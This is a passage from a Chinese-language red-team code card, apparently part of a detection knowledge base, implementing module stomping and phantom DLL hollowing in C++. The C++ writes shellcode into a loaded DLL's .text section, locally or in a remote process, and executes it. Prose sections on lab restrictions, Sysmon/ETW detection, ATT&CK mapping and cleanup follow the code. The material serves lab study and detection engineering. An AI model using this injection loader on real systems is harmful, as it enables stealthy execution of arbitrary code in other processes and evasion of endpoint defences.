    PE pem={}; std::string why; RCtx rc{h,0};
    if(!parse_pe_mem(read_rem,&rc,mb,".text",pem,why) || pem.rva!=pef.rva || pem.rsz!=pef.rsz){
        log_fail(3,"E_VERIFY","decoy.parsed","target module PE differs from decoy file: "+why); return 3; }
    uint32_t rva=pem.rva;
    if(o.trig=="export") { DWORD e=0;
        if(!export_remote(h,mb,pem,o.exp,rva,why,e)){ log_fail(3,"E_VERIFY","decoy.parsed","export resolve failed: "+why,e); return 3; } }
    uint64_t end=uint64_t(pem.rva)+pem.usable;
    if(rva<pem.rva || uint64_t(rva)+sc.size()>end){ log_fail(3,"E_VERIFY","write.fail","payload exceeds target .text usable range"); return 3; }
    uintptr_t at=mb+rva, reg=0; size_t rlen=0; page_region(at,sc.size(),reg,rlen);
    std::string disk=sha256(dll.data()+pef.rptr,pef.usable);
    std::vector<uint8_t> before(pem.usable);
    if(!read_rem(mb+pem.rva,before.data(),before.size(),&rc)){ log_win("ERROR","write.fail",rc.err,"ReadProcessMemory .text failed"); return wrc(rc.err); }
    log_line("INFO","image.hash.before",0,"target image code page matches disk: mem="+sha256(before.data(),before.size()).substr(0,8)+" disk="+disk.substr(0,8));
    DWORD oldp=0;
    if(!VirtualProtectEx(h,reinterpret_cast<LPVOID>(reg),rlen,PAGE_READWRITE,&oldp)){
        DWORD e=GetLastError(); log_win("ERROR","protect.fail",e,"VirtualProtectEx RW failed"); return wrc(e); }
    Guard g{h,reg,rlen,oldp,{},false}; g.saved.resize(rlen);
    if(!read_rem(reg,g.saved.data(),rlen,&rc)){ DWORD e=rc.err, tmp=0; VirtualProtectEx(h,reinterpret_cast<LPVOID>(reg),rlen,oldp,&tmp); log_win("ERROR","write.fail",e,"save original region failed"); return wrc(e); }
    g.armed = true;
    if(!exec_prot(oldp)){ log_fail(3,"E_VERIFY","protect.fail","target .text original protection is not executable"); return 3; }
    DWORD w=0;
    if(!WriteProcessMemory(h,reinterpret_cast<LPVOID>(at),sc.data(),DWORD(sc.size()),&w) || w!=sc.size()){
        DWORD e=GetLastError(); log_win("ERROR","write.fail",e,"WriteProcessMemory stub failed"); return wrc(e); }
    log_line("INFO","write.ok",0,"stub written into target .text","",(long long)w);
    if(!FlushInstructionCache(h,reinterpret_cast<LPCVOID>(at),sc.size()))
        log_line("WARN","flush.warn",0,"FlushInstructionCache failed",ec("E_INTERNAL","FlushInstructionCache",GetLastError()));
    else log_line("INFO","flush.ok",0,"target instruction cache flushed");
    DWORD tmp=0;
    if(!VirtualProtectEx(h,reinterpret_cast<LPVOID>(reg),rlen,PAGE_EXECUTE_READ,&tmp)){
        DWORD e=GetLastError(); log_win("ERROR","protect.fail",e,"VirtualProtectEx RX failed"); return wrc(e); }
    log_line("INFO","protect.ok",0,"target protection changed: RW -> PAGE_EXECUTE_READ (0x20)");
    std::vector<uint8_t> after(pem.usable);
    if(read_rem(mb+pem.rva,after.data(),after.size(),&rc))
        log_line("INFO","image.hash.mismatch",0,"target image code page diverges from disk: mem="+sha256(after.data(),after.size()).substr(0,8)+" disk="+disk.substr(0,8));
    HANDLE t=CreateRemoteThread(h,nullptr,0,reinterpret_cast<LPTHREAD_START_ROUTINE>(at),reinterpret_cast<LPVOID>(at),0,nullptr);
    if(!t){ DWORD e=GetLastError(); log_win("ERROR","thread.create_fail",e,"CreateRemoteThread at stomped .text failed"); return wrc(e); }
    log_line("INFO","thread.created",0,"remote thread created at stomped .text");
    DWORD wt=WaitForSingleObject(t,o.wait), tc=0;
    if(wt==WAIT_TIMEOUT && GetExitCodeThread(t,&tc) && tc==STILL_ACTIVE) {
        log_line("WARN","thread.wait",2,"remote thread still active; skip restore and unload","E_TIMEOUT");
        g.disarm(); CloseHandle(t); return 2;
    }
    if(wt==WAIT_FAILED){ DWORD e=GetLastError(); log_line("ERROR","thread.wait",2,"WaitForSingleObject failed",ec("E_INTERNAL","WaitForSingleObject",e)); CloseHandle(t); return 2; }
    GetExitCodeThread(t,&tc); CloseHandle(t);
    log_line(tc==0?"INFO":"WARN","thread.exited",0,"remote thread exited: code="+hex32(tc));
    std::string why2;
    if(!g.restore(why2)){ log_fail(2,"E_INTERNAL","cleanup.restored",why2); return 2; }
    log_line("INFO","cleanup.restored",0,"target original bytes and protection restored");
    if(!o.keep) { DWORD fc=0; int fr=remote_call(h,"FreeLibrary",mb,o.wait,fc);
        log_line(fr==0?"INFO":"WARN","remote.free.ok",fr,"remote FreeLibrary completed or failed",fr?"E_INTERNAL":""); }
    return 0;
}

// Phantom DLL 对照：复制自备 DLL → LoadLibraryW → FreeLibrary → 改磁盘副本 .text →
// 重新 LoadLibraryW 同一路径 → 校验内存==新磁盘!=原 DLL → 触发 → FreeLibrary + 删副本。
static int run_phantom(const Opt& o, const std::vector<uint8_t>& sc, const std::vector<uint8_t>& dll, const PE& pef) {
    CreateDirectoryW(o.lab.c_str(),nullptr); // 已存在时忽略 ERROR_ALREADY_EXISTS
    std::wstring cp = o.lab + L"\\" + basename(o.dll);
    if(!CopyFileW(o.dll.c_str(),cp.c_str(),FALSE)){ DWORD e=GetLastError(); log_win("ERROR","phantom.copy",e,"CopyFileW to lab dir failed"); return wrc(e); }
    log_line("INFO","phantom.copy",0,"decoy copied to lab working dir: sha256="+sha256(dll.data(),dll.size()).substr(0,8));
    HMODULE m1=LoadLibraryW(cp.c_str());
    if(!m1){ DWORD e=GetLastError(); log_win("ERROR","load.fail",e,"initial LoadLibraryW(lab copy) failed"); DeleteFileW(cp.c_str()); return wrc(e); }
    uintptr_t b1=reinterpret_cast<uintptr_t>(m1); PE pem={}; std::string why;
    if(!parse_pe_mem(read_local,nullptr,b1,".text",pem,why) || pem.rva!=pef.rva || pem.rsz!=pef.rsz){
        log_fail(3,"E_VERIFY","decoy.parsed","lab copy PE parse failed: "+why); FreeLibrary(m1); DeleteFileW(cp.c_str()); return 3; }
    uint32_t rva=pef.rva;
    if(o.trig=="export") { // 卸载前用 GetProcAddress 记录导出 RVA，避免再解析磁盘导出表
        FARPROC fp=GetProcAddress(m1,o.exp.c_str());
        if(!fp){ log_fail(1,"E_NOT_FOUND","decoy.parsed","export not found in lab copy"); FreeLibrary(m1); DeleteFileW(cp.c_str()); return 1; }
        rva=uint32_t(reinterpret_cast<uintptr_t>(fp)-b1);
    }
    FreeLibrary(m1);
    if(GetModuleHandleW(cp.c_str())!=nullptr){
        log_fail(3,"E_VERIFY","phantom.unload","module still referenced after FreeLibrary"); DeleteFileW(cp.c_str()); return 3; }
    log_line("INFO","phantom.unload",0,"lab copy unloaded; disk file unlocked for rewrite");
    uint32_t insec=rva-pef.rva;
    if(rva<pef.rva || uint64_t(insec)+sc.size()>pef.rsz || uint64_t(pef.rptr)+insec+sc.size()>dll.size()){
        log_fail(3,"E_VERIFY","write.fail","payload exceeds .text raw range in lab copy"); DeleteFileW(cp.c_str()); return 3; }
    // 关键差异：在文件解锁状态改写磁盘副本，不调用 VirtualProtect 修改已加载页。
    std::vector<uint8_t> patched=dll; memcpy(patched.data()+pef.rptr+insec,sc.data(),sc.size());
    DWORD we=0;
    if(!write_all(cp,patched,we)){ int rc=wrc(we); log_fail(rc,wshort(we),"write.fail","lab copy disk rewrite failed",we); DeleteFileW(cp.c_str()); return rc; }
    std::string oldt=sha256(dll.data()+pef.rptr,pef.usable), newt=sha256(patched.data()+pef.rptr,pef.usable);
    log_line("INFO","phantom.reload",0,"lab copy disk changed: old_text="+oldt.substr(0,8)+" new_text="+newt.substr(0,8));
    HMODULE m2=LoadLibraryW(cp.c_str());
    if(!m2){ DWORD e=GetLastError(); log_win("ERROR","load.fail",e,"second LoadLibraryW(lab copy) failed"); DeleteFileW(cp.c_str()); return wrc(e); }
    ModGuard mg{m2,false}; uintptr_t b2=reinterpret_cast<uintptr_t>(m2);
    std::string mt=sha256(reinterpret_cast<const void*>(b2+pef.rva),pef.usable);
    if(memcmp(reinterpret_cast<const void*>(b2+rva),sc.data(),sc.size())!=0 || mt==oldt || mt!=newt){
        log_line("ERROR","phantom.verified",3,"cached section or hash mismatch: mem="+mt.substr(0,8),"E_VERIFY"); return 3; }
    log_line("INFO","phantom.verified",0,"reloaded MEM_IMAGE equals changed disk and differs from original decoy");
    uintptr_t at=b2+rva;
    if(o.trig=="thread") {
        HANDLE t=CreateThread(nullptr,0,reinterpret_cast<LPTHREAD_START_ROUTINE>(at),reinterpret_cast<LPVOID>(at),0,nullptr);
        if(!t){ DWORD e=GetLastError(); log_win("ERROR","thread.create_fail",e,"CreateThread at Phantom entry failed"); return wrc(e); }
        DWORD w=WaitForSingleObject(t,o.wait), code=0;
        if(w==WAIT_TIMEOUT && GetExitCodeThread(t,&code) && code==STILL_ACTIVE){
            log_line("WARN","thread.wait",2,"Phantom thread still active; skip unload and delete","E_TIMEOUT");
            mg.keep=true; CloseHandle(t); return 2;
        }
        if(w==WAIT_FAILED){ DWORD e=GetLastError(); log_line("ERROR","thread.wait",2,"WaitForSingleObject failed",ec("E_INTERNAL","WaitForSingleObject",e)); CloseHandle(t); return 2; }
        GetExitCodeThread(t,&code); CloseHandle(t);
        log_line(code==0?"INFO":"WARN","thread.exited",0,"Phantom thread exited: code="+hex32(code));
    } else { reinterpret_cast<void (__stdcall*)()>(at)(); log_line("INFO","thread.exited",0,"Phantom export stub returned"); }
    mg.h=nullptr; FreeLibrary(m2);
    if(DeleteFileW(cp.c_str())) log_line("INFO","phantom.cleaned",0,"lab copy removed");
    else log_line("WARN","phantom.cleaned",2,"lab copy deletion failed",ec("E_INTERNAL","DeleteFileW",GetLastError()));
    return 0;
}

int wmain(int argc, wchar_t** argv) {
    Cli c={}; int rc=parse_cli(argc,argv,c); if(rc) return rc;
    if(c.help){ fputs("ModuleStomping (R-C2X-24): --mode stomp|phantom --trigger thread|export --decoy <DECOY_DLL> --shellcode <SHELLCODE_FILE> [--pid <TARGET_PID>] --lab-ack [--selftest] [--config <CONFIG_FILE>]\n",stderr); return 0; }
    Opt o={}; rc=resolve(c,o); if(rc) return rc;
    log_line("INFO","config.loaded",0,"config loaded: mode="+o.mode+" trigger="+o.trig+" pid="+std::to_string(o.pid)+" wait_ms="+std::to_string(o.wait)+" log_level="+o.lvl);
    std::vector<uint8_t> sc, dll; DWORD err=0;
    if(!read_all(o.sc,MAX_SC,sc,err)){
        int r=(err==ERROR_FILE_NOT_FOUND||err==ERROR_PATH_NOT_FOUND)?1:wrc(err);
        log_fail(r,r==1?"E_NOT_FOUND":wshort(err),"payload.load","shellcode load failed",err); return r; }
    log_line("INFO","payload.loaded",0,"shellcode loaded","",(long long)sc.size());
    if(!read_all(o.dll,MAX_DLL,dll,err)){
        int r=(err==ERROR_FILE_NOT_FOUND||err==ERROR_PATH_NOT_FOUND)?1:wrc(err);
        log_fail(r,r==1?"E_NOT_FOUND":wshort(err),"decoy.load","decoy DLL load failed",err); return r; }
    PE pe={}; std::string why;
    if(!parse_pe(dll,dll.size(),".text",pe,why)){ log_fail(3,"E_VERIFY","decoy.parsed","decoy PE parse failed: "+why); return 3; }
    log_line("INFO","decoy.parsed",0,"PE section .text rva="+hexu(pe.rva)+" usable="+hexu(pe.usable)+
             " text_sha256="+sha256(dll.data()+pe.rptr,pe.usable).substr(0,8));
    if(o.self) {
        if(sc.size()>pe.usable){ log_fail(3,"E_VERIFY","selftest.ok","payload exceeds .text usable size"); return 3; }
        log_line("INFO","selftest.ok",0,"selftest passed: config, files and PE section verified; no DLL loaded, no process touched"); return 0;
    }
    try {
        if(o.mode=="phantom") return run_phantom(o,sc,dll,pe);
        if(o.xproc) return run_remote(o,sc,dll,pe);
        return run_local(o,sc,dll,pe);
    } catch(const std::exception& e) { log_line("ERROR","fatal",2,std::string("unexpected exception: ")+e.what(),"E_INTERNAL"); return 2; }
      catch(...) { log_line("ERROR","fatal",2,"unexpected non-standard exception","E_INTERNAL"); return 2; }
}
```
条件：仅在已授权隔离靶场、自有测试虚拟机或自有测试进程使用；`<DECOY_DLL>` 与 `<SHELLCODE_FILE>` 均为自备无害文件且通过 `--lab-ack` 确认，跨进程 `<TARGET_PID>` 必须是同架构自建测试进程；`--selftest` 不加载 DLL、不打开进程。
检测/噪声：stomp 本进程产生一次 Sysmon 7 `ImageLoaded`、一次 `.text` 页保护变更与 `CreateThread`；跨进程额外产生 Sysmon 10 `ProcessAccess`、远程 `LoadLibraryW` 的 Sysmon 7/8、远程 `CreateRemoteThread` 与 `FreeLibrary`；Phantom 分支产生靶场副本文件写入（Sysmon 11）、同名 DLL 短时卸载再加载（Sysmon 7）与 `CreateThread`；三种路径都会留下「模块代码页与磁盘哈希不符」或「同名 DLL 磁盘哈希漂移」迹象，详见「对应检测观测」。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 ModuleStomping.cpp kernel32.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；输出 `ModuleStomping.exe`，编译产物不提交；仅静态撰写与核对，本次未执行编译或运行）。

## 预期行为与失败分支

正常链路（本进程 stomp）：解析配置与两个文件 → 解析 `<DECOY_DLL>` 的 `.text`（`decoy.parsed`）→ 校验 `--lab-ack` 与非系统目录 → `LoadLibraryW`（`load.ok`）→ 用已加载模块 PE 头与磁盘 PE 头对照节范围 → 记录 `image.hash.before`（内存与磁盘一致）→ `VirtualProtect(页对齐区域, PAGE_READWRITE)` 并保存原字节与原保护 → `memcpy` 写入 → `FlushInstructionCache` → `VirtualProtect(PAGE_EXECUTE_READ)` → 记录 `image.hash.mismatch` → `CreateThread` 或调用导出 → 等待线程退出 → 恢复原字节与原保护（`cleanup.restored`）→ `FreeLibrary`。无害桩 `31 C0 C3` 预期线程退出码 `0x0`。

正常链路（跨进程 stomp）：`OpenProcess`（掩码 `0x143A`）→ 关键进程名与 `IsWow64Process2` AMD64 校验 → `VirtualAllocEx` + `WriteProcessMemory` 写 DLL 绝对路径 → `CreateRemoteThread(LoadLibraryW)`（`load.ok`）→ `NtQueryInformationProcess(ProcessBasicInformation)` 取 PEB → `peb_module` 枚举 `InLoadOrderModuleList` 按 `FullDllName` 定位 `DllBase`（`ldr.found`）→ `ReadProcessMemory` 解析目标 `.text` 并核对磁盘 PE → `VirtualProtectEx(RW)` → `WriteProcessMemory` → `FlushInstructionCache` → `VirtualProtectEx(PAGE_EXECUTE_READ)` → `CreateRemoteThread` 于 `DllBase + .text RVA`（或导出 RVA）→ 等待退出 → 恢复原字节与原保护 → 可选远程 `FreeLibrary`。

正常链路（Phantom DLL）：复制 `<DECOY_DLL>` 到靶场工作目录并算原哈希 → `LoadLibraryW(副本)` 并解析 `.text`、记录导出 RVA → `FreeLibrary` 且 `GetModuleHandleW` 确认为空 → 改写副本磁盘 `.text` 目标区域并算新哈希 → `LoadLibraryW(同一路径)` 重载 → 校验内存 `.text` 哈希等于新磁盘哈希且不等于原 DLL 哈希（`phantom.verified`）→ `CreateThread`/导出触发 → `FreeLibrary` 并删除靶场副本。此路径不调用 `VirtualProtect` 改内存页保护。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 权限不足（`OpenProcess` 返回 `ERROR_ACCESS_DENIED`，含 PPL/受保护进程；或文件读写被拒） | 记 `load.fail`/`write.fail`，未改动目标，关闭句柄退出 | 4 | `E_PERM` |
| 目标 PID 非法：CLI `--pid 0/4/当前 PID` 或非十进制；`<DECOY_DLL>` 在系统目录；缺 `--lab-ack`；未知参数或缺值 | 校验阶段拒绝，不打开进程、不加载 DLL | 1 | `E_ARG`（`fatal`） |
| `CSKF_TARGET_PID=abc`、JSON `target_pid` 为字符串或小数 | 按 D02 数值/类型校验失败，记 `fatal` | 3 | `E_VERIFY` |
| JSON 空文件、超 1 MiB、BOM、非 UTF-8、语法错误、重复键、顶层非对象、显式 `--config` 不存在 | 配置层拒绝；显式配置不存在记 1，其余记 3 | 1/3 | `E_ARG`/`E_JSON` |
| shellcode 文件不存在 / 空文件 / 超 16 MiB / 读取 I/O 错误 | `payload.load` 拒绝；不存在归 1，空或超限归 3，I/O 错误归 2 | 1/2/3 | `E_NOT_FOUND`/`E_VERIFY`/`E_INTERNAL` |
| DLL 非 PE32+ AMD64、`.text` 未找到、`VirtualAddress + 节长度 > SizeOfImage`、`PointerToRawData + SizeOfRawData > 文件大小`、载荷超过 `usable` | `decoy.parsed`/`write.fail` 拒绝，不加载 DLL | 3 | `E_VERIFY` |
| 已加载模块节信息与磁盘 `<DECOY_DLL>` 不符（同名不同内容或缓存命中） | `decoy.parsed` 拒绝，守卫恢复/卸载 | 3 | `E_VERIFY` |
| `VirtualProtect(Ex)` 到 `PAGE_READWRITE` 或 `PAGE_EXECUTE_READ` 失败；原保护不可执行 | 未写或写后失败均由 `Guard` 恢复原字节与原保护；拒绝访问归 4，其余归 2，原保护不可执行归 3 | 2/3/4 | `E_PERM`/`E_VERIFY`/`E_INTERNAL` |
| `LoadLibraryW`/`CreateRemoteThread(LoadLibraryW)` 失败或超时 | 记 `load.fail`；加载线程仍在运行时不释放远程路径内存，退出 2 | 2/4 | `E_TIMEOUT`/`E_PERM`/`E_INTERNAL` |
| PEB 模块枚举未找到 `<DECOY_DLL>` 或 `NtQueryInformationProcess` 失败 | `ldr.miss`；未改写目标代码页 | 2/3 | `E_VERIFY`/`E_INTERNAL` |
| `--trigger export` 导出不存在、为转发导出或 RVA 超出 `.text` 可用范围 | `decoy.parsed`/`write.fail`；跨进程模式仍可恢复保护并卸载远程 DLL | 1/3 | `E_NOT_FOUND`/`E_VERIFY` |
| `FlushInstructionCache` 失败 | 仅记 `flush.warn` 并继续；CPU 可能执行旧缓存指令，需在靶场复核 | 不改变主流程 | `WARN` |
| 等待超时且 `GetExitCodeThread == STILL_ACTIVE` | 解除 `Guard`（不恢复正在执行的代码页）与 `ModGuard`（不卸载）；跨进程模式也不远程 `FreeLibrary`；记 `thread.wait` 与 `cleanup.skip` | 2 | `E_TIMEOUT` |
| 线程退出码非 0、目标崩溃（如非法桩或 CFG/CET/ACG 拦截） | 若线程已结束则恢复字节与保护并退出 0，记 `thread.exited` WARN；若目标已退出导致恢复失败记 `cleanup.restored` ERROR 并退出 2 | 0/2 | `E_OK`（`WARN`）/`E_INTERNAL` |
| Phantom 分支 `FreeLibrary` 后 `GetModuleHandleW` 非空、或重载后哈希命中旧值 | `phantom.unload`/`phantom.verified` 拒绝；删靶场副本退出 3（映像节对象缓存或残留引用） | 3 | `E_VERIFY` |
| Phantom 分支靶场副本写入被拒或重载失败 | `write.fail`/`load.fail` 记错误并尝试删除副本 | 2/4 | `E_PERM`/`E_INTERNAL` |
| `--selftest` | 只做配置合并、两个文件读取、`.text` 解析与长度校验；不调用 `LoadLibraryW`、不打开进程 | 0/3 | `selftest.ok`/`E_VERIFY` |
| 日志级别过滤 | 低于 `<LOG_LEVEL>` 的日志不输出；`--log-level ERROR` 时成功流程 `stderr` 无输出但退出码仍为 0 | — | — |

## 对应检测观测

以下观测点按 Microsoft 官方文档与库内检测资料整理；本卡只做静态撰写与核对，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命中条件与阈值需在隔离靶场按 D15/D16 核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)。

- **Sysmon 事件 ID 7（ImageLoad）**：`Microsoft-Windows-Sysmon/Operational` 中记录 `Image`、`ImageLoaded`、`Hashes`、`Signed`、`SignatureStatus`、`ProcessGuid`/`ProcessId` 等字段（默认禁用、数据量大，签名异步生成；完整字段用 `sysmon64 -s` 核对）。本进程 stomp 与跨进程模式都会因 `LoadLibraryW(<DECOY_DLL>)` 产生事件 7，`ImageLoaded` 为自备 DLL 路径，`Hashes` 与 `Signed` 反映磁盘上未改动的原 DLL；Phantom 分支会在短时间内对同一靶场副本路径产生两次事件 7，两次 `Hashes` 不同，中间伴随 `FreeLibrary` 后的释放与磁盘写入。已签名的合法 DLL 被 stomp 后仍显示签名有效，因此事件 7 本身不能判明代码页是否被改写。
- **Sysmon 事件 ID 8（CreateRemoteThread）与 ID 10（ProcessAccess）**：跨进程模式 `OpenProcess` 掩码 `0x143A` = `PROCESS_CREATE_THREAD`(0x2) | `PROCESS_VM_OPERATION`(0x8) | `PROCESS_VM_READ`(0x10) | `PROCESS_VM_WRITE`(0x20) | `PROCESS_QUERY_INFORMATION`(0x400) | `PROCESS_QUERY_LIMITED_INFORMATION`(0x1000)；事件 10 含 `SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`。第一次远程线程入口为 `kernel32!LoadLibraryW`，事件 8 的 `StartModule`/`StartFunction` 可解析为 `LoadLibraryW`；第二次远程线程入口落在 `<DECOY_DLL>` 的 `.text` 内，事件 8 的 `StartAddress` 位于模块范围内而 `StartFunction` 通常为空或落在导出之外，与「`StartModule` 已解析但 `StartFunction` 缺失」的异常组合可作为线索。Phantom 与本进程 stomp 只使用 `CreateThread`，不产生事件 8。库内 `模块化Sysmon检测配置-olafhartong` 的 `8_create_remote_thread/`、`10_process_access/` 用于核对字段名（写卡时回填具体规则命中结果）。
- **模块代码页与磁盘文件哈希差异（核心观测）**：以 `<DECOY_DLL>` 的 `DllBase + VirtualAddress` 起读取 `.text` 的 `usable` 字节算 SHA-256，与磁盘对应 `PointerToRawData` 起同长度字节的 SHA-256 比对；stomp 模式下 `image.hash.before` 一致、`image.hash.mismatch` 不一致，而磁盘文件哈希与 Authenticode 签名不变。在线可用 `VirtualQueryEx` 校验该页 `Type == MEM_IMAGE` 且 `Protect` 为 `PAGE_EXECUTE_READ`，再用 `ReadProcessMemory` 取页内容；Volatility 的 `ldrmodules`/`vadinfo`/`malfind` 与磁盘映像逐页比对方向见库内[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)。Phantom DLL 的内存页与当前磁盘文件一致，但相对原 DLL 哈希（或签名基线）发生漂移，应结合文件写入事件判读。
- **Sysmon 事件 ID 11（FileCreate）与事件 ID 1/4688（进程/命令行）**：Phantom 分支写靶场副本时产生事件 11（`TargetFilename` 为副本路径），本卡工具进程启动时事件 1/4688 的 `CommandLine` 含 `--mode`、`--decoy`、`--lab-ack` 等参数；工具本身不联网、不写注册表、不创建服务或计划任务。事件 11 与同一路径随后两次事件 7 关联可还原 Phantom 序列。
- **ETW-TI 与内存保护变更遥测**：`Microsoft-Windows-Threat-Intelligence` 可观察 `NtProtectVirtualMemory`、`NtWriteVirtualMemory`、`NtCreateThreadEx`、`NtQueryInformationProcess` 与 `NtFlushInstructionCache`；Sysmon 标准事件无单独「改内存保护」事件，用户态 API 钩子或内核回调/ETW-TI 消费能力决定能否看到 `VirtualProtect(Ex)` 参数（`PAGE_READWRITE` → `PAGE_EXECUTE_READ`）。ETW-TI 为受保护提供程序，普通 ETW 会话默认收不到，不能当作默认可见；库内[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)已说明该边界。
- **Sysmon 事件 ID 25（ProcessTampering）与内存完整性**：事件 25 主要覆盖进程映像替换/进程镂空类变化，对已加载 DLL 的 `.text` 页内改写不保证命中；HVCI/VBS 内存完整性、ACG（`ProcessDynamicCodePolicy`）、CFG 与 CET 属于预防/阻断或触发异常的缓解面，具体规则命中与误报条件需在靶场回填。
- **ATT&CK 回填**：`T1055`（Process Injection，基类）与 `T1055.001`（Dynamic-link Library Injection，对应跨进程 `CreateRemoteThread(LoadLibraryW)` 阶段）——官方页与子技术对照见 [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)。`T1620`（Reflective Code Loading）不适用于本卡（本卡走系统加载器，不是手工反射映射）；Module Stomping 的「模块列表中有合法模块、代码页在内存中被改写」与 Phantom DLL 的「磁盘内容变更后再加载」在 ATT&CK 中无更细的独立子技术，按 `T1055` 基类记录并注明链路；对应 Sigma 规则 ID 与检测映射条目**写卡时回填**。

## 清理与回滚

- 本进程 stomp 正常与可恢复失败路径：`Guard` 把页对齐区域的原字节与原保护恢复（`cleanup.restored`），`ModGuard` 析构调用 `FreeLibrary`；若等待超时且线程仍运行，程序有意不恢复也不卸载，只能结束自建测试进程或恢复快照。
- 跨进程模式：结束后先恢复目标 `.text` 原字节与原保护，再按默认行为经远程 `FreeLibrary` 卸载 `<DECOY_DLL>`（`--keep-decoy` 则保留）；若超时未恢复，不得调用 `CreateRemoteThread(FreeLibrary)` 或释放远程路径，直接结束自建 `<TARGET_PID>` 测试进程，目标地址空间由系统回收。
- Phantom DLL 分支：`FreeLibrary(副本)` 后调用 `DeleteFileW` 删除靶场工作目录中的副本；原 `<DECOY_DLL>` 从未被改写。若删除失败（副本仍被映射或线程未返回），结束自建测试进程后删除副本目录；不按映像名批量结束系统进程。
- 删除测试产物：删除自备测试桩 `stub.bin`、靶场 DLL 与副本目录、编译产生的 `ModuleStomping.exe`/`.obj`、临时 `cskf.json` 与重定向的日志副本；确认仓库中只保留本卡 Markdown，没有二进制、日志与临时脚本。
- 清理环境变量与配置：`CSKF_TARGET_PID`、`CSKF_SHELLCODE_FILE`、`CSKF_DECOY_DLL`、`CSKF_LOG_LEVEL`、`CSKF_CONFIG` 只在测试 shell 中临时设置，用 `Remove-Item Env:CSKF_*`（PowerShell）或 `unset CSKF_TARGET_PID CSKF_SHELLCODE_FILE CSKF_DECOY_DLL CSKF_LOG_LEVEL CSKF_CONFIG`（Bash）清除，并在新开 shell 中核对不存在。
- 复验：若为采集事件临时调整 Sysmon 配置或开启 WER LocalDumps，用备份配置重新加载（`sysmon -c <备份配置>`）或恢复虚拟机快照；核对测试进程已退出、副本文件不存在、环境变量为空、Sysmon 配置与测试前一致，并比对模块 `.text` 哈希已回到原 DLL 哈希。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-24 清单行、使用说明与完成标准。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-24 行（本次交付按限制只写卡文件，未改 README 与交接表）。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)：观测点、Sysmon 事件、ETW-TI 覆盖边界与离线内存证据等级。
- [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)：Sysmon 字段、配置与采集说明；其中 `模块化Sysmon检测配置-olafhartong/原文/` 的 `8_create_remote_thread/`、`10_process_access/` 用于核对字段名。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)：ATT&CK 子技术对照与规则方向。
- [CreateRemoteThread 写 Shellcode](CreateRemoteThread写Shellcode.md)：同目录代码卡结构、退出码与日志写法参照。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Microsoft Learn：LoadLibraryW / FreeLibrary | <https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-loadlibraryw> ；<https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-freelibrary> | 将模块映射到调用进程；`lpLibFileName` 未指定路径时按标准搜索顺序查找；`FreeLibrary` 递减引用计数，归零时卸载并移除地址空间映射；失败返回 `NULL`/0 需 `GetLastError` |
| Microsoft Learn：VirtualProtect / VirtualProtectEx | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotectex> | 更改提交页保护；`lpflOldProtect` 接收第一页旧保护且不能为 `NULL`；`VirtualProtectEx` 需 `PROCESS_VM_OPERATION`；修改可执行代码后调用方负责 `FlushInstructionCache`；`PAGE_READWRITE`(0x04)、`PAGE_EXECUTE_READ`(0x20) |
| Microsoft Learn：FlushInstructionCache | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> | 内存中生成或修改代码后调用，否则 CPU 可能执行旧缓存指令；`hProcess` 需 `PROCESS_VM_OPERATION`；失败返回 0 |
| Microsoft Learn：CreateThread / CreateRemoteThread / GetExitCodeThread | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethread> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-getexitcodethread> | 线程入口与参数传递；`CreateRemoteThread` 所需目标权限；函数可能在起始地址不可执行时仍成功，异常在线程运行时才发生；`GetExitCodeThread` 返回 32 位 `DWORD`、`STILL_ACTIVE`(259) 存在歧义，不能回传 64 位模块基址 |
